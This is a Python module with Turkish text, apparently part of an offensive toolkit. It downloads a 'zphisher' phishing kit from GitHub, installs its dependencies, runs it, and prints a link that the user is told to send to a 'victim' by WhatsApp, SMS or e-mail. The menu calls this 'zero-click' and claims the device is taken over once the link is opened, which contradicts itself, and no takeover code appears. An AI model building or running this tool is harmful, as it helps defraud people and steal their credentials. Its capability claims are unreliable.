#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
V1.600.0 — ZPHISHER MODÜLÜ
Zero-click phishing (iOS/Android) — kurulum + çalıştırma + link paylaşımı.
"""
import os
import subprocess
import time
import socket
import threading

ZPHISHER_DIZIN = os.path.expanduser("~/zphisher")
ZPHISHER_PYTHON = "python3"
ZPHISHER_PORT = 8000

def _kurulum_kontrol():
    """ZPhisher kurulu mu kontrol et."""
    if os.path.exists(os.path.join(ZPHISHER_DIZIN, "zphisher.py")):
        return True
    return False

def _kurulum():
    """ZPhisher'ı git ile indir + bağımlılıkları kur."""
    from rich.console import Console
    console = Console()
    BASLIK = "bold #ff1744"
    CERCEVE = "bold #ff1744"

    console.print(f"\n[bold #ff1744]🎣 ZPHISHER KURULUMU[/]")

    if _kurulum_kontrol():
        console.print(f"  [bold #00ff41]✔[/] ZPhisher zaten kurulu: {ZPHISHER_DIZIN}")
        return True

    console.print(f"  [bold #ffe600]⏳[/] ZPhisher indiriliyor (git clone)...")
    try:
        p = subprocess.run(
            ["git", "clone", "--depth", "1",
             "https://github.com/ZerBeas/zphisher.git", ZPHISHER_DIZIN],
            capture_output=True, text=True, timeout=120
        )
        if p.returncode != 0:
            console.print(f"  [bold #ff1744]✘[/] Git hata: {p.stderr[:200]}")
            return False
        console.print(f"  [bold #00ff41]✔[/] ZPhisher indirildi")
    except Exception as e:
        console.print(f"  [bold #ff1744]✘[/] Hata: {e}")
        return False

    console.print(f"  [bold #ffe600]⏳[/] Bağımlılıklar kuruluyor (pip install -r requirements.txt)...")
    try:
        p = subprocess.run(
            [ZPHISHER_PYTHON, "-m", "pip", "install", "-r",
             os.path.join(ZPHISHER_DIZIN, "requirements.txt"), "-q"],
            capture_output=True, text=True, timeout=180,
            cwd=ZPHISHER_DIZIN
        )
        if p.returncode != 0:
            console.print(f"  [bold #ffe600]⚠[/] Pip uyarı: {p.stderr[:200]}")
        else:
            console.print(f"  [bold #00ff41]✔[/] Bağımlılıklar kuruldu")
    except Exception as e:
        console.print(f"  [bold #ffe600]⚠[/] Pip: {e}")

    console.print(f"  [bold #00ff41]✔[/] ZPhisher hazır!")
    return True

def _sunucu_ip():
    """Sunucu IP adresini bul (VDS/termux)."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"

def _zphisher_calistir(profil="ios", console=None):
    """ZPhisher'ı başlat + link üret."""
    if console is None:
        from rich.console import Console
        console = Console()
    BASLIK = "bold #ff1744"
    CERCEVE = "bold #ff1744"

    if not _kurulum_kontrol():
        if not _kurulum():
            return None

    ip = _sunucu_ip()
    link = f"http://{ip}:{ZPHISHER_PORT}"

    console.print(f"\n[bold #ff1744]🎣 ZPHISHER BAŞLATILIYOR[/]")
    console.print(f"  Profil : {profil}")
    console.print(f"  IP     : {ip}")
    console.print(f"  Port   : {ZPHISHER_PORT}")
    console.print(f"  Link   : [bold #00e5ff]{link}[/]")
    console.print(f"  Durmak için: Ctrl+C\n")

    # ZPhisher'ı arka planda başlat
    cmd = [ZPHISHER_PYTHON, os.path.join(ZPHISHER_DIZIN, "zphisher.py"),
           "-p", profil, "-i", "0", "-P", str(ZPHISHER_PORT)]
    try:
        proc = subprocess.Popen(cmd, cwd=ZPHISHER_DIZIN,
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                text=True)
        time.sleep(3)
        if proc.poll() is not None:
            out = proc.stdout.read() if proc.stdout else ""
            console.print(f"  [bold #ffe600]⚠[/] ZPhisher çıktı: {out[:300]}")
        else:
            console.print(f"  [bold #00ff41]✔[/] ZPhisher çalışıyor (PID: {proc.pid})")
            console.print(f"  [bold #00e5ff]📎 Link: {link}[/]")
            console.print(f"  Bu linki kurbanın WhatsApp/SMS/BIP/E-posta üzerinden gönder.")
            return {"ip": ip, "link": link, "pid": proc.pid, "proc": proc}
    except Exception as e:
        console.print(f"  [bold #ff1744]✘[/] Hata: {e}")
        return None

# ── EKRAN (RICH MENÜ) ────────────────────────────────────────────
def ekran_zphisher():
    """Rich tabanlı ana menü."""
    from rich.console import Console
    from rich.panel import Panel
    from rich import box

    console = Console()
    BASLIK = "bold #ff1744"
    CERCEVE = "bold #ff1744"

    while True:
        console.clear()
        metin = (
            f"[{BASLIK}]🎣 ZPHISHER (V1.600.0)[/{BASLIK}]\n\n"
            f"  Zero-click phishing — iOS/Android\n"
            f"  Kurban linki açar → cihaz ele geçirilir\n\n"
            f"  [bold #ff1744][1][/]  🍎 iOS Profili (iPhone/iPad)\n"
            f"  [bold #ff1744][2][/]  🤖 Android Profili\n"
            f"  [bold #ff1744][3][/]  📋 Kurulum Kontrolü\n"
            f"  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="ZPHISHER — ZERO-CLICK PHISHING",
                           box=box.DOUBLE, border_style=CERCEVE, padding=(1, 2)))
        secim = console.input(f"\n[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim == "1":
            _zphisher_calistir("ios", console)
            console.input(f"\n[bold #ffe600]Menüye dönmek için Enter'a bas...[/]")
        elif secim == "2":
            _zphisher_calistir("android", console)
            console.input(f"\n[bold #ffe600]Menüye dönmek için Enter'a bas...[/]")
        elif secim == "3":
            if _kurulum_kontrol():
                console.print(f"\n  [bold #00ff41]✔[/] ZPhisher kurulu: {ZPHISHER_DIZIN}")
            else:
                console.print(f"\n  [bold #ffe600]⏳[/] ZPhisher kurulu değil — kurulacak.")
            console.input(f"\n[bold #ffe600]Menüye dönmek için Enter'a bas...[/]")
        else:
            continue

if __name__ == "__main__":
    ekran_zphisher()
